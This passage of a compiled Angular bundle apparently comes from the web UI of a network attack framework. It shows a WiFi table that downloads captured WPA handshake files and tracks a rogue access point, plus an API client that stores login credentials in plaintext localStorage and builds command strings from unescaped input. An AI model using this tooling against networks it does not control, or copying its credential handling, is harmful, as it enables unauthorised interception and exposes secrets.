ICBmb250LXNpemU6IDAuOHJlbTtcbiAgcGFkZGluZzogMC4ycmVtIDAuNTVyZW07XG4gIGJvcmRlci1yYWRpdXM6IDNweDtcbn1cbi53aWZpLXZpZXctdGFicyAuYmFkZ2Uge1xuICBmb250LXNpemU6IDAuNjVyZW07XG4gIG1hcmdpbi1sZWZ0OiAzcHg7XG59Il19 */"

/***/ }),

/***/ "./src/app/components/wifi-table/wifi-table.component.ts":
/*!***************************************************************!*\
  !*** ./src/app/components/wifi-table/wifi-table.component.ts ***!
  \***************************************************************/
/*! exports provided: WifiTableComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "WifiTableComponent", function() { return WifiTableComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _services_sort_service__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ../../services/sort.service */ "./src/app/services/sort.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/clipboard.service */ "./src/app/services/clipboard.service.ts");






var WifiTableComponent = /** @class */ (function () {
    function WifiTableComponent(api, sortService, omnibar, clipboard) {
        this.api = api;
        this.sortService = sortService;
        this.omnibar = omnibar;
        this.clipboard = clipboard;
        this.aps = [];
        this.visibleWPS = null;
        this.visibleClients = {};
        this.visibleMenu = null;
        this.visibleClientMenu = null;
        this.currAP = null;
        this.hopping = true;
        this.view = 'recon';
        this.rogue = null;
        this.rogueClients = 0;
        this.lastRogueRunning = false;
        this.sort = { field: 'rssi', direction: 'asc', type: '' };
        this.update(this.api.session);
    }
    WifiTableComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.api.onNewData.subscribe(function (session) {
            _this.update(session);
        });
        this.sortSub = this.sortService.onSort.subscribe(function (event) {
            _this.sort = event;
            _this.sortService.sort(_this.aps, event);
        });
    };
    WifiTableComponent.prototype.ngOnDestroy = function () {
        this.sortSub.unsubscribe();
    };
    WifiTableComponent.prototype.setAlias = function (host) {
        $('#in').val(host.alias);
        $('#inhost').val(host.mac);
        $('#inputModalTitle').html('Set alias for ' + host.mac);
        $('#inputModal').modal('show');
    };
    WifiTableComponent.prototype.doSetAlias = function () {
        $('#inputModal').modal('hide');
        var mac = $('#inhost').val();
        var alias = $('#in').val();
        if (alias.trim() == "")
            alias = '""';
        this.api.cmd("alias " + mac + " " + alias);
    };
    WifiTableComponent.prototype.pathFriendlyName = function (ap) {
        var bssid = ap.mac.replaceAll(':', '');
        var essid = ap.hostname.replaceAll(/[^a-zA-Z0-9]+/g, '');
        return essid != '' ? essid + '_' + bssid : bssid;
    };
    WifiTableComponent.prototype.handshakeFileFor = function (ap) {
        var isAggregate = this.api.env('wifi.handshakes.aggregate');
        if (isAggregate == 'true') {
            return this.api.env('wifi.handshakes.file');
        }
        else {
            var paths = this.api.env('wifi.handshakes.file').split('/');
            paths.pop();
            var parent_1 = paths.join('/');
            var file = this.pathFriendlyName(ap) + ".pcap";
            return parent_1 + '/' + file;
        }
    };
    WifiTableComponent.prototype.downloadHandshakeFor = function (ap) {
        console.log('downloadHandshakeFor', ap);
        var filePath = this.handshakeFileFor(ap);
        var fileName = filePath.split('/').at(-1);
        this.api.readFile(filePath).subscribe(function (val) {
            var file = new File([val], fileName, { type: 'application/octect-stream' });
            var isChrome = !!window['chrome'];
            var isIE = !!document['documentMode'];
            var isEdge = !isIE && !!window['StyleMedia'];
            if (isChrome) {
                var url = window['URL'] || window['webkitURL'];
                var downloadLink = $('<a></a>');
                downloadLink.attr('href', url.createObjectURL(file));
                downloadLink.attr('target', '_self');
                downloadLink.attr('download', fileName);
                downloadLink[0].click();
            }
            else if (isEdge || isIE) {
                window.navigator.msSaveOrOpenBlob(file, fileName);
            }
            else {
                var fileURL = URL.createObjectURL(file);
                window.open(fileURL);
            }
        }, function (error) {
            alert(error.error);
        }, function () {
            console.log("read file done");
        });
    };
    WifiTableComponent.prototype.update = function (session) {
        this.wifi = this.api.module('wifi');
        if (this.wifi && this.wifi.state && this.wifi.state.channels) {
            this.hopping = this.wifi.state.channels.length > 1;
        }
        if (this.wifi && this.wifi.state && this.wifi.state.rogue) {
            this.rogue = this.wifi.state.rogue;
            var running = !!this.rogue.running;
            // Show the Rogue AP view automatically when the rogue AP starts
            // (from this UI or from the bettercap prompt), but let the user
            // switch back to recon while it keeps running.
            if (running && !this.lastRogueRunning) {
                this.view = 'rogue';
            }
            this.lastRogueRunning = running;
            this.rogueClients = this.rogue.clients ? this.rogue.clients.length : 0;
        }
        if (!session) {
            return;
        }
        if ($('.menu-dropdown').is(':visible'))
            return;
        var aps = session.wifi['aps'];
        if (aps.length == 0)
            this.currAP = null;
        this.aps = aps;
        this.sortService.sort(this.aps, this.sort);
        if (this.currAP != null) {
            for (var i = 0; i < this.aps.length; i++) {
                var ap = this.aps[i];
                if (ap.mac == this.currAP.mac) {
                    this.currAP = ap;
                    break;
                }
            }
            this.sortService.sort(this.currAP.clients, this.sort);
        }
    };
    WifiTableComponent = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Component"])({
            selector: 'ui-wifi-table',
            template: __webpack_require__(/*! ./wifi-table.component.html */ "./src/app/components/wifi-table/wifi-table.component.html"),
            styles: [__webpack_require__(/*! ./wifi-table.component.scss */ "./src/app/components/wifi-table/wifi-table.component.scss")]
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"], _services_sort_service__WEBPACK_IMPORTED_MODULE_2__["SortService"], _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__["OmniBarService"], _services_clipboard_service__WEBPACK_IMPORTED_MODULE_5__["ClipboardService"]])
    ], WifiTableComponent);
    return WifiTableComponent;
}());



/***/ }),

/***/ "./src/app/guards/auth.guard.ts":
/*!**************************************!*\
  !*** ./src/app/guards/auth.guard.ts ***!
  \**************************************/
/*! exports provided: AuthGuard */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "AuthGuard", function() { return AuthGuard; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! ../services/api.service */ "./src/app/services/api.service.ts");




var AuthGuard = /** @class */ (function () {
    function AuthGuard(router, api) {
        this.router = router;
        this.api = api;
    }
    AuthGuard.prototype.canActivate = function (route, state) {
        if (this.api.Ready()) {
            return true;
        }
        this.router.navigate(['/login'], { queryParams: { returnTo: state.url } });
        return false;
    };
    AuthGuard = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Injectable"])({ providedIn: 'root' }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_angular_router__WEBPACK_IMPORTED_MODULE_2__["Router"],
            _services_api_service__WEBPACK_IMPORTED_MODULE_3__["ApiService"]])
    ], AuthGuard);
    return AuthGuard;
}());



/***/ }),

/***/ "./src/app/services/api.service.ts":
/*!*****************************************!*\
  !*** ./src/app/services/api.service.ts ***!
  \*****************************************/
/*! exports provided: Settings, Credentials, ApiService */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "Settings", function() { return Settings; });
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "Credentials", function() { return Credentials; });
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "ApiService", function() { return ApiService; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_common_http__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/common/http */ "./node_modules/@angular/common/fesm5/http.js");
/* harmony import */ var compare_versions__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! compare-versions */ "./node_modules/compare-versions/index.js");
/* harmony import */ var compare_versions__WEBPACK_IMPORTED_MODULE_3___default = /*#__PURE__*/__webpack_require__.n(compare_versions__WEBPACK_IMPORTED_MODULE_3__);
/* harmony import */ var rxjs_Observable__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! rxjs/Observable */ "./node_modules/rxjs-compat/_esm5/Observable.js");
/* harmony import */ var rxjs_operators__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! rxjs/operators */ "./node_modules/rxjs/_esm5/operators/index.js");
/* harmony import */ var rxjs_internal_observable_interval__WEBPACK_IMPORTED_MODULE_6__ = __webpack_require__(/*! rxjs/internal/observable/interval */ "./node_modules/rxjs/internal/observable/interval.js");
/* harmony import */ var rxjs_internal_observable_interval__WEBPACK_IMPORTED_MODULE_6___default = /*#__PURE__*/__webpack_require__.n(rxjs_internal_observable_interval__WEBPACK_IMPORTED_MODULE_6__);
/* harmony import */ var rxjs_add_operator_map__WEBPACK_IMPORTED_MODULE_7__ = __webpack_require__(/*! rxjs/add/operator/map */ "./node_modules/rxjs-compat/_esm5/add/operator/map.js");
/* harmony import */ var rxjs_add_operator_catch__WEBPACK_IMPORTED_MODULE_8__ = __webpack_require__(/*! rxjs/add/operator/catch */ "./node_modules/rxjs-compat/_esm5/add/operator/catch.js");
/* harmony import */ var _environments_environment__WEBPACK_IMPORTED_MODULE_9__ = __webpack_require__(/*! ../../environments/environment */ "./src/environments/environment.ts");










var Settings = /** @class */ (function () {
    function Settings() {
        this.schema = document.location.protocol || 'http:';
        this.host = document.location.hostname || "127.0.0.1";
        this.port = (document.location.protocol || 'http:') == 'http:' ? '8081' : '8083';
        this.path = '/api';
        this.interval = 1000;
        this.events = 25;
        this.muted = [];
        this.omnibar = true;
        this.pinned = {
            modules: {},
            caplets: {}
        };
    }
    Settings.prototype.URL = function () {
        return this.schema + '//' + this.host + ':' + this.port + this.path;
    };
    Settings.prototype.Warning = function () {
        if (this.host == 'localhost' || this.host == '127.0.0.1')
            return false;
        return this.schema != 'https:';
    };
    Settings.prototype.isPinned = function (name) {
        return (name in this.pinned.modules) || (name in this.pinned.caplets);
    };
    Settings.prototype.pinToggle = function (name, what) {
        if (what == 'caplet') {
            if (this.isPinned(name))
                delete this.pinned.caplets[name];
            else
                this.pinned.caplets[name] = true;
        }
        else {
            if (this.isPinned(name))
                delete this.pinned.modules[name];
            else
                this.pinned.modules[name] = true;
        }
    };
    Settings.prototype.from = function (obj) {
        this.schema = obj.schema || this.schema;
        this.host = obj.host || this.host;
        this.port = obj.port || this.port;
        this.path = obj.path || this.path;
        this.interval = obj.interval || this.interval;
        this.events = obj.events || this.events;
        this.muted = obj.muted || this.muted;
        this.omnibar = obj.omnibar || this.omnibar;
        this.pinned = obj.pinned || this.pinned;
    };
    Settings.prototype.save = function () {
        localStorage.setItem('settings', JSON.stringify({
            schema: this.schema,
            host: this.host,
            port: this.port,
            path: this.path,
            interval: this.interval,
            events: this.events,
            muted: this.muted,
            omnibar: this.omnibar,
            pinned: this.pinned
        }));
    };
    return Settings;
}());

var Credentials = /** @class */ (function () {
    function Credentials() {
        this.valid = false;
        this.user = "";
        this.pass = "";
        this.headers = null;
    }
    Credentials.prototype.set = function (user, pass) {
        this.user = user;
        this.pass = pass;
        this.headers = new _angular_common_http__WEBPACK_IMPORTED_MODULE_2__["HttpHeaders"]().set("Authorization", "Basic " + btoa(this.user + ":" + this.pass));
    };
    Credentials.prototype.save = function () {
        localStorage.setItem('auth', JSON.stringify({
            username: this.user,
            password: this.pass
        }));
    };
    Credentials.prototype.clear = function () {
        this.user = "";
        this.pass = "";
        this.headers = null;
    };
    return Credentials;
}());

var ApiService = /** @class */ (function () {
    function ApiService(http) {
        var _this = this;
        this.http = http;
        // what API to interact with and how to interact with it
        this.settings = new Settings();
        // updated session object
        this.session = null;
        // updated events objects
        this.events = new Array();
        // current /api/session execution time in milliseconds
        this.ping = 0;
        // true if updates have been paused
        this.paused = false;
        // filled if /api/session can't be retrieved
        this.error = null;
        // if filled it will pass the parameter once to /api/session
        this.sessionFrom = '';
        // if filled it will pass the parameter once to /api/events
        this.eventsFrom = '';
        // triggerd when the session object has been updated
        this.onNewData = new _angular_core__WEBPACK_IMPORTED_MODULE_1__["EventEmitter"]();
        // triggered when the events have been updated
        this.onNewEvents = new _angular_core__WEBPACK_IMPORTED_MODULE_1__["EventEmitter"]();
        // triggered when the user credentials are not valid
        this.onLoggedOut = new _angular_core__WEBPACK_IMPORTED_MODULE_1__["EventEmitter"]();
        // triggered when the user credentials are valid and he's just been logged in
        this.onLoggedIn = new _angular_core__WEBPACK_IMPORTED_MODULE_1__["EventEmitter"]();
        // triggered when there's an error (either bad auth or just the api is down) on /api/session
        this.onSessionError = new _angular_core__WEBPACK_IMPORTED_MODULE_1__["EventEmitter"]();
        // triggered when a command returns an error
        this.onCommandError = new _angular_core__WEBPACK_IMPORTED_MODULE_1__["EventEmitter"]();
        this.creds = new Credentials();
        // we use these observable objects to return a cached
        // version of the session or the events when an error
        // occurs
        this.cachedSession = new rxjs_Observable__WEBPACK_IMPORTED_MODULE_4__["Observable"](function (observer) {
            observer.next(_this.session);
            observer.complete();
        });
        this.cachedEvents = new rxjs_Observable__WEBPACK_IMPORTED_MODULE_4__["Observable"](function (observer) {
            observer.next(_this.events);
            observer.complete();
        });
        // credentials might be stored in the local storage already,
        // try to load and authenticate with them in order to restore
        // the user session
        this.loadStorage();
    }
    // return true if the user is logged in with valid credentials
    // and we got the first session object
    ApiService.prototype.Ready = function () {
        return this.creds.valid && this.session && this.session.modules && this.session.modules.length > 0;
    };
    // return a module given its name
    // TODO: just use a dictionary for session.modules!
    ApiService.prototype.module = function (name) {
        for (var i = 0; i < this.session.modules.length; i++) {
            var mod = this.session.modules[i];
            if (mod.name == name) {
                return mod;
            }
        }
        return null;
    };
    ApiService.prototype.env = function (name) {
        for (var key in this.session.env.data) {
            if (name == key)
                return this.session.env.data[key];
        }
        return "";
    };
    // start polling /api/events every second
    ApiService.prototype.pollEvents = function () {
        var _this = this;
        console.log("api.pollEvents() started");
        return Object(rxjs_internal_observable_interval__WEBPACK_IMPORTED_MODULE_6__["interval"])(this.settings.interval)
            .pipe(Object(rxjs_operators__WEBPACK_IMPORTED_MODULE_5__["startWith"])(0), Object(rxjs_operators__WEBPACK_IMPORTED_MODULE_5__["switchMap"])(function () { return _this.getEvents(); }));
    };
    // start polling /api/session every second
    ApiService.prototype.pollSession = function () {
        var _this = this;
        console.log("api.pollSession() started");
        return Object(rxjs_internal_observable_interval__WEBPACK_IMPORTED_MODULE_6__["interval"])(this.settings.interval)
            .pipe(Object(rxjs_operators__WEBPACK_IMPORTED_MODULE_5__["startWith"])(0), Object(rxjs_operators__WEBPACK_IMPORTED_MODULE_5__["switchMap"])(function () { return _this.getSession(); }));
    };
    // set the user credentials and try to login
    ApiService.prototype.login = function (username, password) {
        console.log("api.login()");
        this.creds.set(username, password);
        return this.getSession();
    };
    // log out the user
    ApiService.prototype.logout = function () {
        if (this.creds.valid == false)
            return;
        console.log("api.logout()");
        this.clearStorage();
        this.creds.valid = false;
    };
    // read settings and user credentials from the local storage if available
    ApiService.prototype.loadStorage = function () {
        var _this = this;
        var sets = localStorage.getItem('settings');
        if (sets) {
            this.settings.from(JSON.parse(sets));
        }
        var auth = localStorage.getItem('auth');
        if (auth) {
            var creds = JSON.parse(auth);
            console.log("found stored credentials");
            this.login(creds.username, creds.password).subscribe(function (session) {
                _this.session = session;
            });
        }
        else {
            this.session = null;
            this.creds.valid = false;
            this.onLoggedOut.emit(null);
        }
    };
    // remove settings and user credentials from the local storage
    ApiService.prototype.clearStorage = function () {
        console.log("api.clearStorage()");
        localStorage.removeItem('auth');
        this.creds.clear();
    };
    // save settings and user credentials to the local storage
    ApiService.prototype.saveStorage = function () {
        this.creds.save();
        this.settings.save();
    };
    // handler for /api/events response
    ApiService.prototype.eventsNew = function (response) {
        if (this.paused == false) {
            this.events = response;
            this.onNewEvents.emit(response);
        }
        return response;
    };
    // handler for /api/events error
    ApiService.prototype.eventsError = function (error) {
        // if /api/events fails, most likely /api/session is failing
        // as well, either due to wrong credentials or to the API not
        // being reachable - let the main session request fail and 
        // set the error state, this one will just fail silently
        // and return the cached events.
        return this.cachedEvents;
    };
    // GET /api/events and return an observable list of events
    ApiService.prototype.getEvents = function () {
        var _this = this;
        if (this.isPaused())
            return this.cachedEvents;
        var from = this.eventsFrom;
        if (from != '') {
            this.eventsFrom = '';
        }
        return this.http
            .get(this.settings.URL() + '/events', {
            headers: this.creds.headers,
            params: { 'from': from, 'n': String(this.settings.events) }
        })
            .map(function (response) { return _this.eventsNew(response); })
            .catch(function (error) { return _this.eventsError(error); });
    };
    // DELETE /api/events and clear events
    ApiService.prototype.clearEvents = function () {
        var _this = this;
        console.log("clearing events");
        this.http
            .delete(this.settings.URL() + '/events', { headers: this.creds.headers })
            .subscribe(function (response) { return _this.eventsNew([]); });
    };
    // set the credentials as valid after a succesfull session request,
    // if the user was logged out, it'll emit the onLoggedIn event
    ApiService.prototype.setLoggedIn = function () {
        var wasLogged = this.creds.valid;
        this.creds.valid = true;
        this.saveStorage();
        // if the user wasn't logged, broadcast the logged in event
        if (wasLogged == false) {
            console.log("loggedin.emit");
            this.onLoggedIn.emit();
        }
        return wasLogged;
    };
    // handler for /api/session error
    ApiService.prototype.sessionError = function (error) {
        this.ping = 0;
        // handle bad credentials and general errors separately
        if (error.status == 401) {
            this.logout();
            console.log("loggedout.emit");
            this.onLoggedOut.emit(error);
        }
        else {
            this.error = error;
            console.log("error.emit");
            this.onSessionError.emit(error);
        }
        // return an observable to the last cached object
        return this.cachedSession;
    };
    // handler for /api/session response
    ApiService.prototype.sessionNew = function (start, response) {
        var wasError = this.error != null;
        this.ping = new Date().getTime() - start.getTime();
        this.error = null;
        // if in prod, make sure we're talking to a compatible API version
        if (compare_versions__WEBPACK_IMPORTED_MODULE_3___default()(response.version, _environments_environment__WEBPACK_IMPORTED_MODULE_9__["environment"].requires) == -1) {
            if (_environments_environment__WEBPACK_IMPORTED_MODULE_9__["environment"].production) {
                this.logout();
                this.onLoggedOut.emit({
                    status: 666,
                    error: "This client requires at least API v" + _environments_environment__WEBPACK_IMPORTED_MODULE_9__["environment"].requires +
                        " but " + this.settings.URL() + " is at v" + response.version
                });
                return response;
            }
        }
        // save credentials and emit logged in event if needed
        var wasLogged = this.setLoggedIn();
        // update the session object instance
        this.session = response;
        var muted = this.module('events.stream').state.ignoring.sort();
        // if we just logged in and the user has muted events in his
        // preferences that are not in the API ignore list, we need to
        // restore them
        if (wasError == true || wasLogged == false) {
            var toRestore = this.settings.muted.filter(function (e) { return !muted.includes(e); });
            if (toRestore.length) {
                console.log("restoring muted events:", toRestore);
                for (var i = 0; i < toRestore.length; i++) {
                    this.cmd("events.ignore " + toRestore[i]);
                }
            }
        }
        // update muted events
        this.settings.muted = muted;
        // inform all subscribers that new data is available
        this.onNewData.emit(response);
        return response;
    };
    ApiService.prototype.isPaused = function () {
        // pause ui updates if:
        //
        // the user excplicitly pressed the paused button
        return this.paused ||
            // an action button is hovered (https://stackoverflow.com/questions/8981463/detect-if-hovering-over-element-with-jquery)
            $('.btn-action').filter(function () { return $(this).is(":hover"); }).length > 0 ||
            // a dropdown is open
            $('.menu-dropdown').is(':visible');
    };
    // GET /api/session and return an observable Session
    ApiService.prototype.getSession = function () {
        var _this = this;
        if (this.isPaused())
            return this.cachedSession;
        var from = this.sessionFrom;
        if (from != '') {
            this.sessionFrom = '';
        }
        var start = new Date();
        return this.http
            .get(this.settings.URL() + '/session', {
            headers: this.creds.headers,
            params: { 'from': from }
        })
            .map(function (response) { return _this.sessionNew(start, response); })
            .catch(function (error) { return _this.sessionError(error); });
    };
    // GET /api/file given its name
    ApiService.prototype.readFile = function (name) {
        console.log("readFile " + name);
        return this.http.get(this.settings.URL() + '/file', {
            headers: this.creds.headers,
            responseType: 'text',
            params: { 'name': name }
        });
    };
    // POST /api/file given its name and new contents
    ApiService.prototype.writeFile = function (name, data) {
        console.log("writeFile " + name + " " + data.length + "b");
        this.paused = false;
        return this.http.post(this.settings.URL() + '/file', new Blob([data]), {
            headers: this.creds.headers,
            params: { 'name': name }
        });
    };
    // POST /api/session to execute a command, can be asynchronous and
    // just broadcast errors via the event emitter, or synchronous and 
    // return a subscribable response
    ApiService.prototype.cmd = function (cmd, sync) {
        var _this = this;
        if (sync === void 0) { sync = false; }
        this.paused = false;
        if (sync) {
            console.log("cmd: " + cmd);
            return this.http.post(this.settings.URL() + '/session', { cmd: cmd }, { headers: this.creds.headers });
        }
        return this.cmd(cmd, true)
            .subscribe(function (val) { }, function (error) { _this.onCommandError.emit(error); }, function () { });
    };
    ApiService = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Injectable"])({
            providedIn: 'root'
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [_angular_common_http__WEBPACK_IMPORTED_MODULE_2__["HttpClient"]])
    ], ApiService);
    return ApiService;
}());



/***/ }),

/***/ "./src/app/services/clipboard.service.ts":
/*!***********************************************!*\
  !*** ./src/app/services/clipboard.service.ts ***!
  \***********************************************/
/*! exports provided: ClipboardService */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "ClipboardService", function() { return ClipboardService; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var ClipboardService = /** @class */ (function () {
    function ClipboardService() {
    }
    // taken from https://stackoverflow.com/questions/400212/how-do-i-copy-to-the-clipboard-in-javascript/30810322
    ClipboardService.prototype.copy = function (text) {
        var textArea = document.createElement("textarea");
        var range = document.createRange();
        textArea.style.position = 'fixed';
        textArea.style.top = '0';
        textArea.style.left = '0';
        // Ensure it has a small width and height. Setting to 1px / 1em
        // doesn't work as this gives a negative w/h on some browsers.
        textArea.style.width = '2em';
        textArea.style.height = '2em';
        // We don't need padding, reducing the size if it does flash render.
        textArea.style.padding = '0';
        // Clean up any borders.
        textArea.style.border = 'none';
        textArea.style.outline = 'none';
        textArea.style.boxShadow = 'none';
        // Avoid flash of white box if rendered for any reason.
        textArea.style.background = 'transparent';
        textArea.value = text;
        textArea.readOnly = false;
        textArea.contentEditable = 'true';
        document.body.appendChild(textArea);
        textArea.select();
        range.selectNodeContents(textArea);
        var s = window.getSelection();
        s.removeAllRanges();
        s.addRange(range);
        textArea.setSelectionRange(0, 999999);
        try {
            var ok = document.execCommand('copy');
            if (!ok) {
                console.log('Copying text command failed');
            }
        }
        catch (err) {
            console.log('Oops, unable to copy', err);
        }
        document.body.removeChild(textArea);
    };
    ClipboardService = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Injectable"])({
            providedIn: 'root'
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [])
    ], ClipboardService);
    return ClipboardService;
}());



/***/ }),

/***/ "./src/app/services/omnibar.service.ts":
/*!*********************************************!*\
  !*** ./src/app/services/omnibar.service.ts ***!
  \*********************************************/
/*! exports provided: OmniBarService */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "OmniBarService", function() { return OmniBarService; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var OmniBarService = /** @class */ (function () {
    function OmniBarService() {
        this.query = '';
    }
    OmniBarService = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Injectable"])({
            providedIn: 'root'
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [])
    ], OmniBarService);
    return OmniBarService;
}());



/***/ }),

/***/ "./src/app/services/sort.service.ts":
/*!******************************************!*\
  !*** ./src/app/services/sort.service.ts ***!
  \******************************************/
/*! exports provided: SortService */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "SortService", function() { return SortService; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");


var SortService = /** @class */ (function () {
    function SortService() {
        this.onSort = new _angular_core__WEBPACK_IMPORTED_MODULE_1__["EventEmitter"]();
    }
    SortService.prototype.emitSort = function (event) {
        this.onSort.emit(event);
    };
    SortService.prototype.sort = function (array, how) {
        // console.log("sorting " + array.length + " elements", how);
        var less = 1;
        var greater = -1;
        if (how.direction == 'desc') {
            less = -1;
            greater = 1;
        }
        if (how.type == 'ip') {
            array.sort(function (a, b) {
                a = a[how.field].split('.');
                b = b[how.field].split('.');
                for (var i = 0; i < a.length; i++) {
                    if ((a[i] = parseInt(a[i])) < (b[i] = parseInt(b[i])))
                        return less;
                    else if (a[i] > b[i])
                        return greater;
                }
                return 0;
            });
        }
        else {
            array.sort(function (a, b) { return a[how.field] < b[how.field] ? less : a[how.field] > b[how.field] ? greater : 0; });
        }
    };
    SortService = tslib__WEBPACK_IMPORTED_MODULE_0__["__decorate"]([
        Object(_angular_core__WEBPACK_IMPORTED_MODULE_1__["Injectable"])({
            providedIn: 'root'
        }),
        tslib__WEBPACK_IMPORTED_MODULE_0__["__metadata"]("design:paramtypes", [])
    ], SortService);
    return SortService;
}());



/***/ }),

/***/ "./src/environments/environment.ts":
/*!*****************************************!*\
  !*** ./src/environments/environment.ts ***!
  \*****************************************/
/*! exports provided: environment */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "environment", function() { return environment; });
/* harmony import */ var _package_json__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! ../../package.json */ "./package.json");
var _package_json__WEBPACK_IMPORTED_MODULE_0___namespace = /*#__PURE__*/__webpack_require__.t(/*! ../../package.json */ "./package.json", 1);
// This file can be replaced during build by using the `fileReplacements` array.
// `ng build --prod` replaces `environment.ts` with `environment.prod.ts`.
// The list of file replacements can be found in `angular.json`.

var environment = {
    production: false,
    name: _package_json__WEBPACK_IMPORTED_MODULE_0__.name,
    requires: _package_json__WEBPACK_IMPORTED_MODULE_0__.requires
};
/*
 * For easier debugging in development mode, you can import the following file
 * to ignore zone related error stack frames such as `zone.run`, `zoneDelegate.invokeTask`.
 *
 * This import should be commented out in production mode because it will have a negative impact
 * on performance if an error is thrown.
 */
// import 'zone.js/dist/zone-error';  // Included with Angular CLI.


/***/ }),

/***/ "./src/main.ts":
/*!*********************!*\
  !*** ./src/main.ts ***!
  \*********************/
/*! no exports provided */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_platform_browser_dynamic__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/platform-browser-dynamic */ "./node_modules/@angular/platform-browser-dynamic/fesm5/platform-browser-dynamic.js");
/* harmony import */ var _app_app_module__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! ./app/app.module */ "./src/app/app.module.ts");
